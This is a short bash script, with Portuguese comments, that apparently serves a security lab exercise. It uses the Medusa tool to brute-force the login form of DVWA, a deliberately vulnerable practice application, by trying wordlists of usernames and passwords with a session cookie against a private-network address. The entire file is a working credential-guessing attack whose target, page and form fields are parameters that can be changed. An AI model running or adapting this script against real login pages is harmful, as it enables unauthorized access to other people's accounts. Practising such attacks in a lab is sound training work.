#!/bin/bash
# Ataque de força bruta ao formulário de login do DVWA (HTTP POST) com Medusa
# Ajuste PHPSESSID/cookie de segurança conforme a sessão atual do DVWA.
# Uso: ./dvwa-bruteforce.sh <IP_DO_ALVO> "<COOKIE>"

TARGET="${1:-192.168.56.102}"
COOKIE="${2:-security=low}"

medusa -h "$TARGET" \
  -U ../wordlists/users_dvwa.txt \
  -P ../wordlists/passwords_dvwa.txt \
  -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=USER&password=PASS&Login=Login' \
  -m FAIL:'Login failed' \
  -m "COOKIE:$COOKIE" \
  -t 6
